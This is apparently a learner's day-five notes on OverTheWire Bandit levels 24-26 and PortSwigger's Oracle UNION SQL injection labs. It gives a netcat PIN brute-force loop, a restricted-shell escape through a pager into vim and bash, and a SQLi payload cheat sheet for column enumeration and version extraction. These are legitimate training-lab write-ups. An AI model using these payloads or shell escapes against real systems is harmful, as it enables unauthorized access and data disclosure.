# Day 5 — Cybersecurity Hands-On Notes

**Repository:** `Harsh-5407/cyber-sec-notes`

**Focus:** OverTheWire Bandit (Levels 24 → 26) & PortSwigger SQLi UNION Attacks (Oracle)

## 1. OverTheWire Bandit: Level 24 → 25

**Goal:** Brute-force a 4-digit PIN daemon listening on `localhost:30002` using the `bandit24` password.

### Concepts Learned

* Automating repetitive network interactions using shell loops and `nc` (Netcat).

* Redirecting command output into a single stream so the server processes all attempts cleanly over one connection.

### Step-by-Step Solution

1. Connect to `bandit24` via SSH.

2. Generate all 10,000 combinations (`<bandit24_password> 0000` through `9999`) using a bash loop and pipe them into `nc localhost 30002`:

   ```bash
   for i in {0000..9999}; do
       echo "<BANDIT24_PASSWORD> $i"
   done | nc localhost 30002
   ```

   *(Optional: Filter out failed attempts with `| grep -v "Wrong"` to isolate the correct response immediately.)*

3. Retrieve the `bandit25` password from the output.

## 2. OverTheWire Bandit: Level 25 → 26

**Goal:** Bypass a restricted login shell (`/usr/bin/showtext`) on `bandit26` to read `/etc/bandit_pass/bandit26`.

### Concepts Learned

* **Restricted Shell Enumeration:** Checking `/etc/passwd` to identify non-standard login shells.

* **Pager Escape (`more` → `vim`):** Shrinking the terminal window vertically forces `more` to pause instead of exiting, allowing you to press `v` to launch `vim` and break out of the restricted environment.

* **Windows OpenSSH Key Troubleshooting:**

  * OverTheWire blocks SSH connections from `localhost`, so the private key (`bandit26.sshkey`) must be copied to the local Windows machine.

  * OpenSSH requires a **trailing newline** at the end of a private key file (without it, OpenSSH throws `invalid format`).

  * Windows file permissions must be locked down to read-only (`:R`) for the current user using `icacls` before `ssh` will accept the key.

### Step-by-Step Solution

1. From `bandit25`, inspect the shell assigned to `bandit26`:

   ```bash
   grep bandit26 /etc/passwd
   # Output: bandit26:x:11026:11026:bandit level 26:/home/bandit26:/usr/bin/showtext
   ```

2. Read the custom shell script:

   ```bash
   cat /usr/bin/showtext
   ```

   It executes `exec more ~/text.txt` and immediately runs `exit 0`.

3. Copy the contents of `~/bandit26.sshkey` to Windows (`Desktop\bandit26.key`), ensuring there is **one blank line (newline)** after `-----END OPENSSH PRIVATE KEY-----`.
   *(Tip: `scp -P 2220 bandit25@bandit.labs.overthewire.org:bandit26.sshkey .` avoids Notepad formatting issues.)*

4. Set strict read-only permissions in Windows Command Prompt (`cmd`):

   ```cmd
   cd %USERPROFILE%\OneDrive\Desktop
   icacls bandit26.key /inheritance:r /grant:r "%username%":R
   ```

   *(If you need to edit the file in Notepad first, grant full control with `icacls bandit26.key /grant:r "%username%":F`, save, then revert to `:R`.)*

5. **Shrink the Command Prompt window vertically** to ~4–5 lines tall so `text.txt` cannot fit on a single screen.

6. Connect directly to `bandit26`:

   ```cmd
   ssh -i bandit26.key bandit26@bandit.labs.overthewire.org -p 2220
   ```

7. When `more` pauses at `--More--(xx%)`, press **`v`** to open **Vim**.

8. Stretch the terminal window back to normal size. Inside Vim, press `Esc` and run:

   ```vim
   :e /etc/bandit_pass/bandit26
   ```

   *(To spawn a full bash shell instead: `:set shell=/bin/bash` then `:shell`.)*

9. Read and save the `bandit26` password.

## 3. PortSwigger Web Security Academy — SQLi UNION Attacks (Oracle)

### Lab: Determining the Number of Columns & Querying Database Version (`FROM dual`)

**Why `FROM dual` is required:** On Oracle databases, every `SELECT` statement must include a `FROM` clause. Running `UNION SELECT NULL--` without specifying a table causes a syntax error (`500 Internal Server Error`). Oracle provides a built-in dummy table called **`dual`** for this exact purpose.

### Step-by-Step Solution

1. **Capture the Request:**
   * Open the lab with **FoxyProxy** routing traffic through **Burp Suite Community Edition**.
   * Click any product category (e.g., **Gifts** or **Accessories**).
   * In **Burp Proxy → HTTP history**, find the `GET /filter?category=...` request and send it to **Repeater** (`Ctrl + R`).

2. **Enumerate the Column Count using `FROM dual`:**
   Send the following payloads in the `category` parameter one by one until you get a **`200 OK`** response:

   ```sql
   '+UNION+SELECT+NULL+FROM+dual--         -> 500 Internal Server Error
   '+UNION+SELECT+NULL,NULL+FROM+dual--    -> 200 OK (2 columns confirmed)
   ```

3. **Test Which Column(s) Accept Text:**
   Replace each `NULL` with a string (like `'a'`) to confirm which column(s) hold string/text data types:

   ```sql
   '+UNION+SELECT+'a',NULL+FROM+dual--     -> 200 OK (Column 1 accepts text)
   '+UNION+SELECT+'a','a'+FROM+dual--      -> 200 OK (Both Column 1 and Column 2 accept text)
   ```

4. **Retrieve the Oracle Database Banner / Version:**
   Once a text-compatible column is confirmed, query **`v$version`** to pull the database banner and solve the lab:

   ```sql
   '+UNION+SELECT+banner,NULL+FROM+v$version--
   ```

   *(Verification: The response returns `200 OK` and displays the Oracle version banner on the page, turning the lab banner green.)*

### Quick Cheat Sheet

* **PostgreSQL / MySQL / SQL Server:** `'+UNION+SELECT+NULL,NULL--`
* **Oracle:** `'+UNION+SELECT+NULL,NULL+FROM+dual--`
* **Oracle version query:** `'+UNION+SELECT+banner,NULL+FROM+v$version--`

## 4. Next Up (Day 6 Preview)

* **PortSwigger SQLi:** Retrieving data from other tables / examining the database on non-Oracle backends.
* **OverTheWire Bandit:** Level 26 → 27 (executing the `bandit27-do` setuid binary from the `bandit26` shell).

## 5. Git Push Commands

Run these from your local repository folder (`cyber-sec-notes`) to wrap up Day 5:

```bash
git status
git add day5_complete_notes.md
git commit -m "Day 5: Bandit 24-26 + PortSwigger Oracle UNION SQLi (FROM dual & v$version)"
git push origin main
```